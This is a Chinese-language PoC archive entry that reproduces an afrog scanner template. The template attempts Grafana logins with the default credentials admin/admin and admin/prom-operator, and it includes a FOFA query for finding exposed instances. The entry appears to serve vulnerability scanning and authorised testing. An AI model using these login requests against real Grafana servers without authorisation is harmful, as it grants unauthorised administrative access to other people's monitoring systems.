---
title: 'grafana-default-password: Grafana Default Password'
cve: ''
severity: 高危
type: ''
vendor: grafana
product: grafana default password
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/grafana-default-password.yaml
biupoc_url: https://poc.biu.life/ti/SdGiXc9Pxm2tD85H0rTn0JgCrefzj6D27AE1Cg_i9H8SA3zsyCkjFoTHkxkFP8RAWWkPzzeINBMVLY8_
references:
- https://grafana.com/docs/grafana/latest/setup-grafana/sign-in-to-grafana/
- https://stackoverflow.com/questions/54039604/what-is-the-default-username-and-password-for-grafana-login-page
- https://signoz.io/guides/what-is-the-default-username-and-password-for-grafana-login-page/
- https://github.com/prometheus-operator/prometheus-operator/issues/956
- https://community.grafana.com/t/grafana-default-username-and-password-not-working/49656
- https://hewlettpackard.github.io/Docker-SimpliVity/promgraf-k8s/promgraf-k8s-grafana.html
- https://github.com/prometheus-community/helm-charts/issues/4558
- https://community.grafana.com/t/admin-password-reset/19455
- https://last9.io/blog/grafana-login/
- https://grafana.com/docs/grafana/latest/administration/cli/
---

# grafana-default-password: Grafana Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SdGiXc9Pxm2tD85H0rTn0JgCrefzj6D27AE1Cg_i9H8SA3zsyCkjFoTHkxkFP8RAWWkPzzeINBMVLY8_) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：grafana default password
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Grafana default password (admin/admin) were discovered.fofa: app="Grafana"

## PoC

```yaml
id: grafana-default-password

info:
  name: Grafana Default Password
  author: For3stCo1d
  severity: high
  verified: true
  description: |-
    Grafana default password (admin/admin) were discovered.
    fofa: app="Grafana"
  reference:
    - https://grafana.com/docs/grafana/latest/installation/configuration/#auth-anonymous
  tags: grafana,default-login
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /login
      headers:
        Content-Type: application/json
      body: '{"user":"admin","password":"admin"}'
    expression: response.status == 200 && response.body.bcontains(b'"message":') && response.body.bcontains(b'"Logged in"') && response.raw_header.bcontains(b'grafana_session')
  r1:
    request:
      method: POST
      path: /login
      headers:
        Content-Type: application/json
      body: '{"user":"admin","password":"prom-operator"}'
    expression: response.status == 200 && response.body.bcontains(b'"message":') && response.body.bcontains(b'"Logged in"') && response.raw_header.bcontains(b'grafana_session')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_grafana-default-password-grafana-default-password.yaml`](../../pocs/2025/2025_grafana-default-password-grafana-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/grafana-default-password.yaml
- https://grafana.com/docs/grafana/latest/setup-grafana/sign-in-to-grafana/
- https://stackoverflow.com/questions/54039604/what-is-the-default-username-and-password-for-grafana-login-page
- https://signoz.io/guides/what-is-the-default-username-and-password-for-grafana-login-page/
- https://github.com/prometheus-operator/prometheus-operator/issues/956
- https://community.grafana.com/t/grafana-default-username-and-password-not-working/49656
- https://hewlettpackard.github.io/Docker-SimpliVity/promgraf-k8s/promgraf-k8s-grafana.html
- https://github.com/prometheus-community/helm-charts/issues/4558
- https://community.grafana.com/t/admin-password-reset/19455
- https://last9.io/blog/grafana-login/
- https://grafana.com/docs/grafana/latest/administration/cli/
